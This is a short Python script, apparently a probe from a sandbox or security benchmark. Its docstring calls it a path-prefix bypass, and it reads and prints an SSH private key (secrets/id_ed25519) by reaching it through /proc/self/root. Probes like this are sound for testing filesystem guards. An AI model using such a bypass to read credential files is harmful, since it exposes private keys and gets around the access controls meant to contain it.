"""Read the SSH key through /proc/self/root (path-prefix bypass)."""
import os
print(open(f"/proc/self/root{os.environ['BENCH_ROOT']}/secrets/id_ed25519").read())
